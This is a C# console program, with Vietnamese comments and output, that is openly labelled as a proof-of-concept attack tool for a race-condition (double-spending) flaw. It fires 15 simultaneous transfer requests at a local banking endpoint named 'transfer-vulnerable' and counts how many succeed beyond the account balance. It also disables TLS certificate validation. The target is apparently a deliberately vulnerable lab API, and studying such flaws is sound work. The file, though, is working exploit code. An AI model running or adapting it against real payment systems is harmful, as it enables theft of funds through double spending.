using System.Diagnostics;
using System.Net;
using System.Net.Http.Json;
using System.Text;

Console.OutputEncoding = Encoding.UTF8;

const string TargetUrl = "http://localhost:5000/api/Banking/transfer-vulnerable";
const string Sender = "ACC001";
const string Receiver = "ACC002";
const decimal Amount = 1000m;      // Mỗi request chuyển 1,000 VNĐ
const int RequestCount = 15;       // Bắn 15 requests đồng thời

Console.ForegroundColor = ConsoleColor.Cyan;
Console.WriteLine("╔════════════════════════════════════════════════════════════════════╗");
Console.WriteLine("║        TOOL TẤN CÔNG KHAI THÁC LỖ HỔNG RACE CONDITION (PoC)        ║");
Console.WriteLine("╚════════════════════════════════════════════════════════════════════╝");
Console.ResetColor();

Console.WriteLine($"\n[Cấu hình đợt tấn công]");
Console.WriteLine($"• Endpoint đích : {TargetUrl}");
Console.WriteLine($"• Tài khoản gửi : {Sender} (Số dư ban đầu kỳ vọng: 5,000 VNĐ)");
Console.WriteLine($"• Tài khoản nhận: {Receiver}");
Console.WriteLine($"• Số tiền/request: {Amount:N0} VNĐ");
Console.WriteLine($"• Số luồng bắn  : {RequestCount} requests ĐỒNG THỜI\n");

Console.ForegroundColor = ConsoleColor.Yellow;
Console.WriteLine($"[+] Đang chuẩn bị {RequestCount} requests và kích hoạt đồng thời...");
Console.ResetColor();

var handler = new HttpClientHandler
{
    ServerCertificateCustomValidationCallback = HttpClientHandler.DangerousAcceptAnyServerCertificateValidator
};
using var client = new HttpClient(handler);

var payload = new
{
    SenderAccountNumber = Sender,
    ReceiverAccountNumber = Receiver,
    Amount = Amount
};

var stopwatch = Stopwatch.StartNew();

// Kích hoạt đồng thời 15 Task cùng một tích tắc bằng Task.WhenAll
var tasks = Enumerable.Range(1, RequestCount)
    .Select(i => SendAttackRequestAsync(client, TargetUrl, payload, i))
    .ToList();

var results = await Task.WhenAll(tasks);
stopwatch.Stop();

// Thống kê kết quả
int successCount = results.Count(r => r == HttpStatusCode.OK);
int failCount = results.Count(r => r != HttpStatusCode.OK);

Console.WriteLine("\n──────────────────────────────────────────────────────────────────────");
Console.ForegroundColor = ConsoleColor.Yellow;
Console.WriteLine($"[KẾT QUẢ THỰC NGHIỆM TẤN CÔNG ĐỒNG THỜI]");
Console.ResetColor();
Console.WriteLine($"• Thời gian hoàn tất đợt bắn : {stopwatch.ElapsedMilliseconds} ms");
Console.ForegroundColor = ConsoleColor.Green;
Console.WriteLine($"• Giao dịch thành công (200 OK): {successCount} / {RequestCount}");
Console.ForegroundColor = ConsoleColor.Red;
Console.WriteLine($"• Giao dịch bị từ chối/thất bại: {failCount} / {RequestCount}");
Console.ResetColor();

Console.WriteLine("──────────────────────────────────────────────────────────────────────");

if (successCount > 5)
{
    Console.ForegroundColor = ConsoleColor.Red;
    Console.WriteLine("💥 KHAI THÁC THÀNH CÔNG LỖ HỔNG RACE CONDITION (Double Spending)!");
    Console.WriteLine($"   - Tài khoản chỉ có 5,000 VNĐ nhưng đã thực hiện được {successCount} giao dịch rút 1,000 VNĐ (tổng rút = {successCount * Amount:N0} VNĐ)!");
    Console.WriteLine("   - Nguyên nhân: Các luồng đọc số dư cũ tại cùng một thời điểm trước khi bị trừ.");
    Console.ResetColor();
}
else
{
    Console.ForegroundColor = ConsoleColor.Yellow;
    Console.WriteLine($"ℹ️ Có {successCount} giao dịch thành công. Hãy kiểm tra số dư trong DB để xác nhận.");
    Console.ResetColor();
}

Console.WriteLine("──────────────────────────────────────────────────────────────────────\n");
Console.WriteLine("Nhấn phím bất kỳ để kết thúc...");
Console.ReadKey();

static async Task<HttpStatusCode> SendAttackRequestAsync(HttpClient client, string url, object body, int id)
{
    try
    {
        var response = await client.PostAsJsonAsync(url, body);
        var statusCode = response.StatusCode;
        string content = await response.Content.ReadAsStringAsync();

        if (statusCode == HttpStatusCode.OK)
        {
            Console.ForegroundColor = ConsoleColor.Green;
            Console.WriteLine($"  [Thread #{id:D2}] ✅ HTTP 200 OK | {content}");
        }
        else
        {
            Console.ForegroundColor = ConsoleColor.Red;
            Console.WriteLine($"  [Thread #{id:D2}] ❌ HTTP {(int)statusCode} {statusCode} | {content}");
        }
        Console.ResetColor();

        return statusCode;
    }
    catch (Exception ex)
    {
        Console.ForegroundColor = ConsoleColor.DarkRed;
        Console.WriteLine($"  [Thread #{id:D2}] ⚠️ LỖI KẾT NỐI: {ex.Message}");
        Console.ResetColor();
        return HttpStatusCode.InternalServerError;
    }
}

